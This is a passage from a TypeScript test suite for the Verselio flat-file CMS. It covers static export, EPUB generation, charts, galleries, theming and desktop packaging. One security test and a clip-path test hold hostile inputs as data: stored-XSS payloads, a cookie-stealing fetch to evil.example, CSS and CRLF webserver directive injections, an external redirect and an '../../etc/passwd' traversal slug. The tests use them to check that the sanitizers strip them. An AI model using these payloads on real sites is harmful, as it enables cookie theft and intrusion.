    assert.ok(postHtml.includes('src="../assets/media/'), 'Gallery images must resolve to bundled ../assets/media/ paths');
    assert.ok(!postHtml.includes('src="#"'), 'Gallery must never fall back to broken src="#" links');
    assert.ok(!postHtml.includes('src="/src/assets/images/'), 'Gallery must not leave raw /src/assets/images/ links in exported HTML');

    const indexHtml = (await zip.file('index.html')?.async('string')) || '';
    const searchHtml = (await zip.file('search.html')?.async('string')) || '';
    const storeHtml = (await zip.file('store.html')?.async('string')) || '';
    assert.ok(indexHtml.includes('data-vsl-search-submit="true"'), 'Header must render magnifying glass search launch button');
    assert.ok(indexHtml.includes('id="vsl-search-bootstrap"'), 'HTML pages must embed inline search index bootstrap');
    assert.ok(searchHtml.includes('data-vsl-page-search-submit="true"'), 'search.html must include magnifying glass submit button');
    assert.ok(storeHtml.includes('id="vsl-store-bootstrap"'), 'store.html must embed inline store catalog bootstrap');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Theme presets (16), image hover motion effects (14), unique per-user star & heart voting, and 3D Depth Parallax Cards work accurately', async () => {
  const {
    THEME_STYLE_PRESETS,
    IMAGE_HOVER_EFFECT_OPTIONS,
    buildScrollEffectsCss,
    DEFAULT_SCROLL_EFFECTS,
  } = await import('../src/utils/effects');
  const {
    applyUniqueStarVote,
    toggleUniqueHeartLike,
    buildPostCardCss,
    DEFAULT_POST_CARD_DESIGN,
  } = await import('../src/utils/postCardDesign');

  assert.ok(THEME_STYLE_PRESETS.length >= 16, `Expected >= 16 Theme Designer presets, got ${THEME_STYLE_PRESETS.length}`);
  assert.ok(IMAGE_HOVER_EFFECT_OPTIONS.length >= 14, `Expected >= 14 Image Hover Motion effects, got ${IMAGE_HOVER_EFFECT_OPTIONS.length}`);

  const hoverCss = buildScrollEffectsCss(DEFAULT_SCROLL_EFFECTS);
  for (const cls of [
    '.vsl-fx-hover-blur',
    '.vsl-fx-hover-colorshift',
    '.vsl-fx-hover-opacity',
    '.vsl-fx-hover-rotate',
    '.vsl-fx-hover-parallax',
    '.vsl-fx-hover-shapemorph',
    '.vsl-fx-hover-glow',
    '.vsl-fx-hover-glassmorphic',
  ]) {
    assert.ok(hoverCss.includes(cls), `Missing hover motion CSS class ${cls}`);
  }

  // Unique star voting: same user voting twice updates their vote without inflating ratingCount
  const basePost = { ratingAvg: 4.0, ratingCount: 2, starVotes: {} as Record<string, number>, likesCount: 5, likeVoters: [] as string[] };
  const v1 = applyUniqueStarVote(basePost, 'user-alice', 5);
  assert.equal(v1.ratingCount, 3);
  assert.equal(v1.userVote, 5);
  assert.equal(v1.starVotes['user-alice'], 5);

  const v2 = applyUniqueStarVote({ ...basePost, ...v1 }, 'user-alice', 2);
  assert.equal(v2.ratingCount, 3, 'Repeat vote by same user must not inflate vote count');
  assert.equal(v2.userVote, 2);
  assert.equal(v2.starVotes['user-alice'], 2);

  // Unique heart likes: toggling adds once and removes cleanly on second click
  const l1 = toggleUniqueHeartLike(basePost, 'user-alice');
  assert.equal(l1.liked, true);
  assert.equal(l1.likesCount, 6);
  const l2 = toggleUniqueHeartLike({ ...basePost, ...l1 }, 'user-alice');
  assert.equal(l2.liked, false);
  assert.equal(l2.likesCount, 5);

  // 3D Depth Parallax & Heart CSS generation
  const cardCss = buildPostCardCss({
    id: 't1',
    name: 'Test',
    description: '',
    canvasColor: '#fff',
    surfaceColor: '#f8fafc',
    inkColor: '#0f172a',
    accentColor: '#2563eb',
    borderRadius: '6px',
    containerMaxWidth: '1140px',
    blocks: [],
    updatedAt: '',
    postCardDesign: {
      ...DEFAULT_POST_CARD_DESIGN,
      effect3d: 'parallax-depth',
      showHeartLike: true,
    },
  });
  assert.ok(cardCss.includes('.vsl-3d-parallax-depth'), 'Card CSS must include 3D Depth Parallax rules');
  assert.ok(cardCss.includes('.vsl-heart-btn'), 'Card CSS must include Heart Like button rules');
});

test('New rich blocks (Flex Gallery, Grid Mosaic, Scrollable Timeline, OpenStreetMap, and all 10 Chart types) render valid HTML5/SVG', async () => {
  const { renderChartBlockToStaticSvg } = await import('../src/utils/content');
  const chartTypes = ['area', 'bar', 'bubble', 'doughnut', 'pie', 'line', 'mixed', 'polarArea', 'radar', 'scatter'] as const;

  for (const chartType of chartTypes) {
    const svg = renderChartBlockToStaticSvg({
      chartType,
      title: `Demo ${chartType}`,
      labels: ['Q1', 'Q2', 'Q3', 'Q4'],
      datasets: [
        {
          id: 'ds-1',
          label: 'Series A',
          data: [12, 24, 18, 32],
          color: '#2563eb',
          points: [
            { x: 10, y: 20, r: 8 },
            { x: 25, y: 40, r: 12 },
          ],
        },
      ],
      showGrid: true,
      legendPosition: 'top',
      smoothTension: 0.35,
      heightPx: 320,
    });
    assert.ok(svg.startsWith('<svg') && svg.endsWith('</svg>'), `Chart type ${chartType} must render valid SVG`);
  }

  const html = renderBlocksToStaticHtml([
    {
      id: 'b-flex',
      type: 'flex_gallery',
      data: {
        flexHeightPx: 460,
        flexSlides: [
          { id: 's1', url: 'assets/media/a.jpg', title: 'Slide One', subtitle: 'First panel', alt: 'A' },
          { id: 's2', url: 'assets/media/b.jpg', title: 'Slide Two', subtitle: 'Second panel', alt: 'B' },
        ],
      },
    },
    {
      id: 'b-mosaic',
      type: 'grid_mosaic',
      data: {
        mosaicColumns: 4,
        mosaicGapPx: 14,
        mosaicRowHeightPx: 180,
        mosaicTiles: [
          { id: 'm1', url: 'assets/media/a.jpg', alt: 'Tile A', caption: 'Hero Tile', colSpan: 2, rowSpan: 2 },
        ],
      },
    },
    {
      id: 'b-time',
      type: 'timeline',
      data: {
        timelineOrientation: 'vertical',
        timelineScrollable: true,
        timelineMaxHeightPx: 360,
        timelineItems: [
          { id: 't1', date: '2026', title: 'Launch', subtitle: 'Milestone', description: 'Released v1.', badge: 'Release' },
        ],
      },
    },
    {
      id: 'b-map',
      type: 'map',
      data: { mapLat: 47.3724, mapLng: 8.5423, mapZoom: 14, mapHeightPx: 360, mapLabel: 'Zurich Studio' },
    },
    {
      id: 'b-chart',
      type: 'charts',
      data: {
        chartConfig: {
          chartType: 'mixed',
          title: 'Revenue vs Visits',
          labels: ['Jan', 'Feb', 'Mar'],
          datasets: [
            { id: 'd1', label: 'Revenue', data: [40, 55, 70], color: '#2563eb', seriesType: 'bar' },
            { id: 'd2', label: 'Visits', data: [30, 50, 65], color: '#10b981', seriesType: 'line' },
          ],
          legendPosition: 'top',
          showGrid: true,
          smoothTension: 0.35,
          heightPx: 320,
        },
      },
    },
  ]);

  assert.ok(html.includes('data-vsl-flex-gallery="true"'));
  assert.ok(html.includes('vsl-mosaic-grid'));
  assert.ok(html.includes('vsl-timeline-scrollable'));
  assert.ok(html.includes('https://www.openstreetmap.org/export/embed.html'));
  assert.ok(html.includes('data-vsl-chart-type="mixed"'));
});

test('EPUB 3.0 Studio compiles custom cover, TOC nav.xhtml, page size, image shape mask, entry order, and block selection filter', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-epub-studio-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const state = cms.getState();
    const published = state.posts.filter((p) => p.status === 'published');
    assert.ok(published.length >= 2);
    const customOrder = [published[1].id, published[0].id];

    const epubBuf = await generateEpubBuffer(state, {
      selectedPostIds: customOrder,
      selectedPageIds: [],
      includedBlockTypes: ['heading', 'paragraph', 'quote'], // intentionally omit gallery & image
      pageSize: 'a5',
      layout: 'classic-book',
      imageShape: 'arch',
      includeCover: true,
      includeToc: true,
      includeDropCaps: true,
      bookTitle: 'Architectural Monograph Edition',
      bookAuthor: 'Claire Laurent',
      publisher: 'Verselio Editions',
      isbn: '978-0-123456-78-9',
    });

    const zip = await JSZip.loadAsync(epubBuf);
    const css = (await zip.file('OEBPS/styles.css')?.async('string')) || '';
    const cover = (await zip.file('OEBPS/cover.xhtml')?.async('string')) || '';
    const nav = (await zip.file('OEBPS/nav.xhtml')?.async('string')) || '';
    const opf = (await zip.file('OEBPS/content.opf')?.async('string')) || '';
    const ch1 = (await zip.file('OEBPS/ch1.xhtml')?.async('string')) || '';

    assert.ok(css.includes('@page{size:A5'), 'EPUB stylesheet must include chosen trim size');
    assert.ok(css.includes('border-radius:48% 48% 6px 6px'), 'EPUB stylesheet must include chosen arch image mask');
    assert.ok(cover.includes('Architectural Monograph Edition'), 'Cover XHTML must include custom book title');
    assert.ok(nav.includes('epub:type="toc"') && nav.includes(published[1].title), 'nav.xhtml must include EPUB 3.0 TOC');
    assert.ok(opf.includes('urn:isbn:978-0-123456-78-9'), 'OPF metadata must include ISBN');
    assert.ok(ch1.includes(published[1].title), 'Chapter 1 must honor custom chapter ordering');
    assert.ok(!ch1.includes('vsl-gallery'), 'Block selection filter must exclude deselected gallery blocks');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Complex Geometric Image Masks presets, transforms, and clip-path sanitization work accurately', async () => {
  const {
    GEOMETRIC_MASK_PRESETS,
    createMaskFromPreset,
    buildGeometricClipPath,
    normalizeGeometricMask,
  } = await import('../src/utils/masks');
  const { sanitizeCssClipPath } = await import('../src/utils/security');

  assert.ok(GEOMETRIC_MASK_PRESETS.length >= 12, 'Should ship at least 12 editable geometric mask presets');

  const hexMask = createMaskFromPreset('hexagon');
  assert.equal(hexMask.enabled, true);
  assert.equal(hexMask.vertices.length, 6);
  const clip = buildGeometricClipPath(hexMask);
  assert.ok(clip && clip.startsWith('polygon(') && clip.endsWith(')'), `Expected valid polygon clip-path, got ${clip}`);

  // Rotation & scale transforms produce clamped valid coordinates
  const rotatedClip = buildGeometricClipPath({ ...hexMask, rotationDeg: 45, scalePct: 110 });
  assert.ok(rotatedClip && rotatedClip !== clip, 'Rotating a geometric mask should alter vertex coordinates');

  // Out-of-bounds vertex counts and extreme coordinates normalize safely
  const normalized = normalizeGeometricMask({
    enabled: true,
    presetId: 'custom',
    rotationDeg: 999,
    scalePct: 10,
    vertices: [
      { x: -50, y: 150 },
      { x: 50, y: 50 },
      { x: 120, y: 10 },
    ],
  });
  assert.equal(normalized.rotationDeg, 180);
  assert.equal(normalized.scalePct, 50);
  assert.equal(normalized.vertices[0].x, 0);
  assert.equal(normalized.vertices[0].y, 100);

  // CSS clip-path injection attempts are blocked
  assert.equal(sanitizeCssClipPath('polygon(0% 0%, 100% 0%, 50% 100%); background:url(javascript:alert(1))'), 'none');
  assert.equal(sanitizeCssClipPath('url(https://evil.example/mask.svg#x)'), 'none');
  assert.equal(sanitizeCssClipPath('polygon(0% 0%, 100% 0%, 50% 100%)'), 'polygon(0% 0%, 100% 0%, 50% 100%)');
});

test('Unified mixed Photo & Video Gallery block mixes photos and videos in one block with geometric masks and video lightbox support', async () => {
  const { createMaskFromPreset } = await import('../src/utils/masks');

  const customMask = createMaskFromPreset('starburst-8');
  const html = renderBlocksToStaticHtml([
    {
      id: 'blk-mixed-gal',
      type: 'gallery',
      data: {
        columns: 3,
        images: [
          {
            url: 'assets/media/photo-1.jpg',
            alt: 'Pavilion exterior',
            caption: 'Dawn facade',
            kind: 'image',
          },
          {
            url: '/api/media/demo-video',
            alt: 'Walkthrough clip',
            caption: 'Courtyard tour',
            kind: 'video',
            posterUrl: 'assets/media/poster-1.jpg',
          },
        ],
      },
    },
    {
      id: 'blk-masked-img',
      type: 'image',
      data: {
        url: 'assets/media/photo-1.jpg',
        alt: 'Masked specimen',
        imageEffects: {
          preset: 'none',
          brightness: 100,
          contrast: 100,
          saturate: 100,
          blur: 0,
          sepia: 0,
          grayscale: 0,
          hueRotate: 0,
          vignette: 0,
          hoverEffect: 'none',
          frame: 'none',
          geometricMask: customMask,
        },
      },
    },
  ]);

  assert.ok(html.includes('data-vsl-lightbox="true"'), 'Unified gallery must enable shared lightbox');
  assert.ok(html.includes('data-media-kind="image"'), 'Unified gallery must emit photo slide metadata');
  assert.ok(html.includes('data-media-kind="video"'), 'Unified gallery must emit video slide metadata');
  assert.ok(html.includes('vsl-gallery-play-badge'), 'Video tiles must render the play badge overlay');
  assert.ok(html.includes('vsl-gallery-type-tag'), 'Video tiles must render the Video indicator badge');
  assert.ok(html.includes('data-poster="assets/media/poster-1.jpg"'), 'Video tiles must preserve poster frame');
  assert.ok(html.includes('clip-path:polygon('), 'Image block must apply geometric mask clip-path');

  // Verify resolveGallerySlides preserves video items from linked Media Library galleries
  const now = new Date().toISOString();
  const resolved = resolveGallerySlides(
    { galleryId: 'gal-mixed' },
    [
      {
        id: 'gal-mixed',
        name: 'Mixed Set',
        slug: 'mixed-set',
        description: '',
        category: 'Editorial',
        tags: [],
        columns: 2,
        mediaIds: ['m-img', 'm-vid'],
        createdAt: now,
        updatedAt: now,
      },
    ],
    [
      {
        id: 'm-img',
        title: 'Still',
        filename: 'still.jpg',
        url: 'assets/media/still.jpg',
        alt: 'Still frame',
        caption: 'Still',
        mimeType: 'image/jpeg',
        kind: 'image',
        sizeBytes: 1000,
        compressedBytes: 800,
        category: 'Editorial',
        tags: [],
        uploadedAt: now,
      },
      {
        id: 'm-vid',
        title: 'Motion',
        filename: 'clip.mp4',
        url: '/api/media/demo-video',
        posterUrl: 'assets/media/still.jpg',
        alt: 'Motion clip',
        caption: 'Motion',
        mimeType: 'video/mp4',
        kind: 'video',
        sizeBytes: 2000,
        compressedBytes: 1800,
        category: 'Editorial',
        tags: [],
        uploadedAt: now,
      },
    ]
  );
  assert.equal(resolved.slides.length, 2);
  assert.equal(resolved.slides[0].kind, 'image');
  assert.equal(resolved.slides[1].kind, 'video');
  assert.equal(resolved.slides[1].posterUrl, 'assets/media/still.jpg');
});

test('Generated static website exports Light & Dark theme palettes, zero-FOUC theme-init.js, and visitor mode switcher', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-dark-light-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    cms.updateState((s) => {
      const theme = s.themes.find((t) => t.id === s.cmsSettings.activeThemeId) || s.themes[0];
      theme.colorModeDefault = 'system';
      theme.allowThemeToggle = true;
      theme.darkCanvasColor = '#0b1120';
      theme.darkSurfaceColor = '#172033';
      theme.darkInkColor = '#f1f5f9';
      theme.darkAccentColor = '#38bdf8';
    });

    const { zipBuffer } = await buildStaticSiteZip(cms.getState());
    const zip = await JSZip.loadAsync(zipBuffer);

    const indexHtml = (await zip.file('index.html')?.async('string')) || '';
    const styleCss = (await zip.file('assets/style.css')?.async('string')) || '';
    const themeInitJs = (await zip.file('assets/theme-init.js')?.async('string')) || '';
    const siteFxJs = (await zip.file('assets/site-fx.js')?.async('string')) || '';

    assert.ok(themeInitJs.includes('verselio_site_theme'), 'assets/theme-init.js must apply saved theme before first paint');
    assert.ok(indexHtml.includes('assets/theme-init.js'), 'Exported HTML must load external theme-init.js without inline JS');
    assert.ok(indexHtml.includes('data-default-theme="system"'), 'HTML root must expose configured default color mode');
    assert.ok(indexHtml.includes('data-vsl-site-theme-toggle="true"'), 'Header must render Light/Dark theme switcher button');
    assert.ok(styleCss.includes(':root[data-theme="dark"]'), 'style.css must define :root[data-theme="dark"] tokens');
    assert.ok(styleCss.includes('--canvas:#0b1120'), 'Dark mode palette must include configured darkCanvasColor');
    assert.ok(styleCss.includes('--accent:#38bdf8'), 'Dark mode palette must include configured darkAccentColor');
    assert.ok(siteFxJs.includes('data-vsl-site-theme-toggle'), 'site-fx.js must bind Light/Dark switcher toggle');
    assert.ok(siteFxJs.includes('vsl-lb-video'), 'site-fx.js lightbox must support video playback');

    // Disabling allowThemeToggle omits the header toggle button
    cms.updateState((s) => {
      const theme = s.themes.find((t) => t.id === s.cmsSettings.activeThemeId) || s.themes[0];
      theme.allowThemeToggle = false;
      theme.colorModeDefault = 'dark';
    });
    const { zipBuffer: noToggleZipBuf } = await buildStaticSiteZip(cms.getState());
    const noToggleZip = await JSZip.loadAsync(noToggleZipBuf);
    const noToggleHtml = (await noToggleZip.file('index.html')?.async('string')) || '';
    assert.ok(noToggleHtml.includes('data-default-theme="dark"'));
    assert.ok(!noToggleHtml.includes('data-vsl-site-theme-toggle="true"'), 'Header toggle must be omitted when allowThemeToggle is false');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Security PoC Verification: exported CMS code blocks XSS, CSS injection, webserver directive injection, weak CSP, DOM URL injection, and slug traversal', async () => {
  const { sanitizeHtmlStrict, safeExportSlug } = await import('../src/utils/security');
  const { buildPostCardCss } = await import('../src/utils/postCardDesign');
  const { buildEpubStylesheet, normalizeEpubOptions } = await import('../src/utils/epub');

  // PoC 1: Stored XSS payloads in WYSIWYG HTML
  const xssPayloads = [
    '<p>Hello</p><img src=x onerror="alert(1)"><svg onload="alert(2)"></svg><script>alert(3)</script>',
    '<a href="javascript:alert(4)" onmouseover="alert(5)">Click</a><iframe srcdoc="<script>alert(6)</script>"></iframe>',
    '<div style="background:url(javascript:alert(7))">styled</div>',
  ];
  for (const payload of xssPayloads) {
    const clean = sanitizeHtmlStrict(payload);
    assert.ok(!/<script/i.test(clean), `Script tag survived: ${clean}`);
    assert.ok(!/\bon\w+\s*=/i.test(clean), `Event handler survived: ${clean}`);
    assert.ok(!/javascript:/i.test(clean), `javascript: URI survived: ${clean}`);
    assert.ok(!/<iframe/i.test(clean), `Iframe survived: ${clean}`);
    assert.ok(!/<svg/i.test(clean), `Inline SVG survived: ${clean}`);
    assert.ok(!/\bstyle\s*=/i.test(clean), `Inline style attribute survived: ${clean}`);
  }

  // PoC 2: Stored XSS in WordPress WXR import
  const maliciousWxr = `<rss><channel><item><title>Evil WP</title><wp:post_type>post</wp:post_type><wp:status>publish</wp:status><wp:post_name>../../evil-wp</wp:post_name><wp:post_date>2026-10-12 09:00:00</wp:post_date><content:encoded><![CDATA[<p>Safe text</p><img src="x" onerror="fetch('https://evil.example/?c='+document.cookie)"><script>alert(1)</script>]]></content:encoded></item></channel></rss>`;
  const parsedWxr = parseWordPressWxrXml(maliciousWxr, 'auth-1');
  const importedHtml = parsedWxr.importedPosts[0].contentHtml || '';
  assert.ok(importedHtml.includes('Safe text'));
  assert.ok(!importedHtml.includes('onerror') && !importedHtml.includes('<script'));

  // PoC 3: CSS injection in Theme, Post Card CSS, and EPUB stylesheet
  const injectedColor = '#000; } body { background: url(https://evil.example/leak) } /*';
  const injectedFont = 'Georgia; } body { z-index:999999 } /*';
  const injectedLen = '12px; } body::after { content:"pwned" } /*' as unknown as '6px';

  const evilTheme = {
    id: 't-evil',
    name: 'Evil',
    description: '',
    canvasColor: injectedColor,
    surfaceColor: injectedColor,
    inkColor: injectedColor,
    accentColor: injectedColor,
    borderRadius: injectedLen,
    containerMaxWidth: injectedLen as unknown as '1140px',
    blocks: [],
    updatedAt: '',
  };
  const cardCss = buildPostCardCss(evilTheme);
  assert.ok(!cardCss.includes('evil.example') && !cardCss.includes('pwned'));

  const epubCss = buildEpubStylesheet(
    normalizeEpubOptions({ bookTitle: 'Test', bookAuthor: 'Author' }),
    evilTheme
  );
  assert.ok(!epubCss.includes('evil.example'));

  // PoC 4-7: Full exported static ZIP security verification
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-sec-poc-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    cms.updateState((s) => {
      const theme = s.themes.find((t) => t.id === s.cmsSettings.activeThemeId) || s.themes[0];
      theme.accentColor = injectedColor;
      theme.canvasColor = injectedColor;
      theme.borderRadius = injectedLen;
      if (s.fonts.presets[0]) {
        s.fonts.presets[0].stack = injectedFont;
      }

      // Inject malicious CRLF/directive aliases and path traversal slug
      s.aliases.push(
        {
          id: 'al-evil-1',
          fromPath: '/old\nAddHandler cgi-script .jpg\n#',
          toPath: '/index.html',
          entryId: s.posts[0].id,
          entryType: 'post',
          createdAt: new Date().toISOString(),
        },
        {
          id: 'al-evil-2',
          fromPath: '/good-from',
          toPath: 'http://evil.example/redirect',
          entryId: s.posts[0].id,
          entryType: 'post',
          createdAt: new Date().toISOString(),
        }
      );
      s.posts[0].slug = '../../etc/passwd';
      s.posts[0].editorMode = 'wysiwyg';
      s.posts[0].contentHtml = '<p>Clean</p><img src=x onerror=alert(1)><a href="javascript:alert(2)">Bad</a>';
    });

    const { zipBuffer } = await buildStaticSiteZip(cms.getState());
    const zip = await JSZip.loadAsync(zipBuffer);

    // Path traversal slug must be confined inside posts/ with no .. segments
    const allFiles = Object.keys(zip.files);
    assert.ok(!allFiles.some((f) => f.includes('..')), `ZIP must never contain parent-directory traversal paths: ${allFiles.join(', ')}`);
    assert.equal(safeExportSlug('../../etc/passwd', 'fallback'), 'etc-passwd');

    // Exported post HTML must strip XSS from WYSIWYG content
    const escapedSlug = safeExportSlug('../../etc/passwd', 'post');
    const postHtml = (await zip.file(`posts/${escapedSlug}.html`)?.async('string')) || '';
    assert.ok(postHtml.includes('Clean'));
    assert.ok(!postHtml.includes('onerror') && !postHtml.includes('javascript:alert'));

    // Exported style.css must neutralize injected theme CSS & font stacks
    const styleCss = (await zip.file('assets/style.css')?.async('string')) || '';
    assert.ok(!styleCss.includes('evil.example') && !styleCss.includes('pwned') && !styleCss.includes('z-index:999999'));

    // Webserver configs must neutralize CRLF directive injection & enforce strict CSP (no unsafe-inline in script-src)
    const htaccess = (await zip.file('.htaccess')?.async('string')) || '';
    const nginxConf = (await zip.file('nginx.conf.sample')?.async('string')) || '';
    const caddyfile = (await zip.file('Caddyfile')?.async('string')) || '';
    const webConfig = (await zip.file('web.config')?.async('string')) || '';
    const netlifyHeaders = (await zip.file('_headers')?.async('string')) || '';

    for (const [name, cfg] of [
      ['.htaccess', htaccess],
      ['nginx.conf.sample', nginxConf],
      ['Caddyfile', caddyfile],
      ['web.config', webConfig],
      ['_headers', netlifyHeaders],
    ]) {
      assert.ok(!cfg.includes('AddHandler'), `${name} must block CRLF/directive injection from aliases`);
      assert.ok(!cfg.includes('evil.example'), `${name} must reject external redirect alias`);
      assert.ok(
        cfg.includes("script-src 'self'") || cfg.includes('script-src &#39;self&#39;'),
        `${name} must enforce strict script-src 'self'`
      );
      assert.ok(!/script-src[^;]*(?:'unsafe-inline'|&#39;unsafe-inline&#39;)/.test(cfg), `${name} must never allow 'unsafe-inline' in script-src`);
      assert.ok(cfg.includes('X-Frame-Options'), `${name} must emit X-Frame-Options`);
      assert.ok(cfg.includes('Permissions-Policy'), `${name} must emit Permissions-Policy`);
    }

    // Exported site-fx.js must escape single quotes & guard URL sinks via safeSiteUrl
    const siteFx = (await zip.file('assets/site-fx.js')?.async('string')) || '';
    assert.ok(siteFx.includes('&#39;'), 'site-fx.js esc() must escape single quotes');
    assert.ok(siteFx.includes('function safeSiteUrl'), 'site-fx.js must define safeSiteUrl() for DOM URL sinks');
    assert.ok(!siteFx.includes('javascript:alert'), 'site-fx.js must be clean');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Native Laptop Desktop App embeds pure built-in webserver inside Electron GUI with zero .bat, npx, or Vite dependencies', () => {
  const wfPath = path.resolve(process.cwd(), '.github', 'workflows', 'verselio-cross-platform.yml');
  const wf = fs.readFileSync(wfPath, 'utf8').replace(/\r\n/g, '\n');
  const builderPath = path.resolve(process.cwd(), 'scripts', 'build-executable.mjs');
  const builder = fs.readFileSync(builderPath, 'utf8').replace(/\r\n/g, '\n');
  const helpersPath = path.resolve(process.cwd(), 'scripts', 'desktop-build-helpers.mjs');
  const helpers = fs.readFileSync(helpersPath, 'utf8').replace(/\r\n/g, '\n');
  const builderCombined = `${builder}\n${helpers}`;
  const electronMainPath = path.resolve(process.cwd(), 'electron', 'main.ts');
  const electronMain = fs.readFileSync(electronMainPath, 'utf8').replace(/\r\n/g, '\n');
  const embeddedServerPath = path.resolve(process.cwd(), 'server', 'verselioServer.ts');
  const embeddedServer = fs.readFileSync(embeddedServerPath, 'utf8').replace(/\r\n/g, '\n');
  const legacyLauncherPath = path.resolve(process.cwd(), 'scripts', 'package-release.mjs');

  assert.equal(fs.existsSync(legacyLauncherPath), false, 'Legacy .bat/.command launcher script must be removed');
  assert.ok(
    !builderCombined.includes('start-verselio.bat') &&
      !builderCombined.includes('Start-Verselio.command') &&
      !builderCombined.includes('[Desktop Entry]'),
    'Desktop builder must never emit .bat, .command, or .desktop external launchers'
  );

  // Critical: electron/main.ts must import pure server/verselioServer (never auto-starting server.ts)
  assert.ok(electronMain.includes("../server/verselioServer"), 'Electron main process must import pure server/verselioServer without top-level auto-start');
  assert.ok(electronMain.includes("host: '127.0.0.1'") && electronMain.includes('fallbackToRandomPort: true'), 'Built-in webserver must bind 127.0.0.1:3000 with automatic free-port fallback');
  assert.ok(electronMain.includes('new BrowserWindow') && electronMain.includes('contextIsolation: true') && electronMain.includes('nodeIntegration: false'), 'Electron GUI must use hardened BrowserWindow');
  assert.ok(electronMain.includes('requestSingleInstanceLock'), 'Desktop app must enforce single-instance focus');
  assert.ok(electronMain.includes('runPackagedSmokeTest'), 'Electron main must support real packaged binary --smoke-test verification');

  // Critical: built-in webserver module must never reference vite, child_process, or npx
  assert.ok(!embeddedServer.includes("import('vite')") && !embeddedServer.includes('child_process') && !embeddedServer.includes('npx'), 'Built-in desktop webserver must have zero Vite, child_process, or npx dependencies');

  assert.ok(builder.includes('electron-builder'), 'Builder must package real GUI executables via electron-builder');
  assert.ok(builder.includes('runPackagedElectronBinarySmokeTest'), 'Builder must execute real packaged Electron binary smoke test');
  assert.ok(builderCombined.includes("target: 'portable'") && builderCombined.includes("target: 'nsis'"), 'Builder must produce Windows Portable .exe and NSIS Setup .exe');
  assert.ok(builderCombined.includes('createMacDmgFromAppBundle') && builderCombined.includes("target: 'AppImage'"), 'Builder must produce macOS .dmg (via native hdiutil) and Linux .AppImage desktop apps');

  assert.ok(!wf.includes('\t'), 'Workflow YAML must not contain tabs');
  assert.ok(!wf.includes('actions/upload-artifact'), 'Workflow must not use actions/upload-artifact (quota exhausted)');
  assert.ok(!wf.includes("cache: 'npm'"), 'Workflow must not use npm cache');
  assert.ok(!wf.includes('<<EOF'), 'Workflow must avoid indented heredoc EOF traps');
  assert.ok(wf.includes('release:\n    types:\n      - published'), 'Workflow must trigger on published GitHub Releases');
  assert.ok(wf.includes('release_version:'), 'Workflow dispatch must allow specifying a release version');
  assert.ok(wf.includes('outputs:\n      publish:') && wf.includes('version: ${{ steps.meta.outputs.version }}'), 'prepare-release must expose resolved version output');
  assert.ok(wf.includes('node scripts/build-executable.mjs ${{ matrix.target }} --arch=${{ matrix.arch }} --smoke-test'), 'Desktop matrix must build and smoke-test native desktop apps');
  assert.ok(
    wf.includes('macos-build:') &&
      wf.includes('macos-fallback:') &&
      wf.includes('node scripts/build-executable.mjs macos --arch=arm64 --smoke-test') &&
      wf.includes('node scripts/build-executable.mjs macos --arch=x64') &&
      wf.includes('extra_arch: arm64'),
    'Workflow must build both arm64 and x64 for macOS (with Linux fallback) and Linux'
  );
  assert.ok(wf.includes('verselio-v${ver}-windows-x64-portable.exe') && wf.includes('verselio-v${ver}-windows-x64-setup.exe'), 'Release summary must verify Windows Portable and Setup EXEs');
  assert.ok(wf.includes('verselio-v${ver}-macos-arm64.dmg') && wf.includes('verselio-v${ver}-macos-x64.dmg'), 'Release summary must verify macOS arm64 and x64 DMGs');
  assert.ok(wf.includes('verselio-v${ver}-linux-x64.AppImage') && wf.includes('verselio-v${ver}-linux-arm64.AppImage'), 'Release summary must verify Linux x64 and arm64 AppImages');
  assert.ok(wf.includes('verselio-v${RELEASE_VERSION}-android-debug.apk'), 'Android build must emit versioned APK filename');
  assert.ok(wf.includes('versionName'), 'Android build must stamp versionName into Gradle config');
  assert.ok(!wf.includes('android-build:\n    name: Build Android APK\n    runs-on: ubuntu-latest\n    needs:\n      - prepare-release\n      - desktop-matrix'), 'Android build must not be blocked by desktop-matrix');
  assert.ok(wf.includes('release-summary:') && wf.includes('GITHUB_STEP_SUMMARY'), 'Workflow must verify uploaded executables and publish download links in step summary');
  assert.ok(wf.includes('browserDownloadUrl'), 'Release summary must link direct browser download URLs');
});

test('Built-in desktop webserver starts cleanly on loopback, serves health API, and falls back automatically when port is busy', async () => {
  const { startVerselioServer } = await import('./verselioServer');
  const tmpVault1 = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-builtin-srv-1-'));
  const tmpVault2 = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-builtin-srv-2-'));
  let srv1: Awaited<ReturnType<typeof startVerselioServer>> | null = null;
  let srv2: Awaited<ReturnType<typeof startVerselioServer>> | null = null;

  try {
    srv1 = await startVerselioServer({
      port: 0,
      host: '127.0.0.1',
      fallbackToRandomPort: true,
      dataDir: tmpVault1,
      isDesktopApp: true,
    });
    assert.ok(srv1.port > 0, 'First built-in webserver must bind a valid port');
    const healthResp = await fetch(`${srv1.url}/api/system/health`);
    assert.equal(healthResp.status, 200);
    const healthJson = (await healthResp.json()) as { ok?: boolean };
    assert.equal(healthJson.ok, true, 'Health endpoint must return ok: true');

    // Attempt to bind the exact same occupied port with fallbackToRandomPort: true
    srv2 = await startVerselioServer({
      port: srv1.port,
      host: '127.0.0.1',
      fallbackToRandomPort: true,
      dataDir: tmpVault2,
      isDesktopApp: true,
    });
    assert.notEqual(srv2.port, srv1.port, 'Built-in webserver must automatically fall back to a free port when preferred port is busy');
    const healthResp2 = await fetch(`${srv2.url}/api/system/health`);
    assert.equal(healthResp2.status, 200);
  } finally {
    if (srv2) await srv2.close();
    if (srv1) await srv1.close();
    fs.rmSync(tmpVault1, { recursive: true, force: true });
    fs.rmSync(tmpVault2, { recursive: true, force: true });
  }
});

test('Post Cards optional showFullContent renders whole post body under picture in static export', async () => {
  const { normalizePostCardDesign } = await import('../src/utils/postCardDesign');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-fullcard-'));
  try {
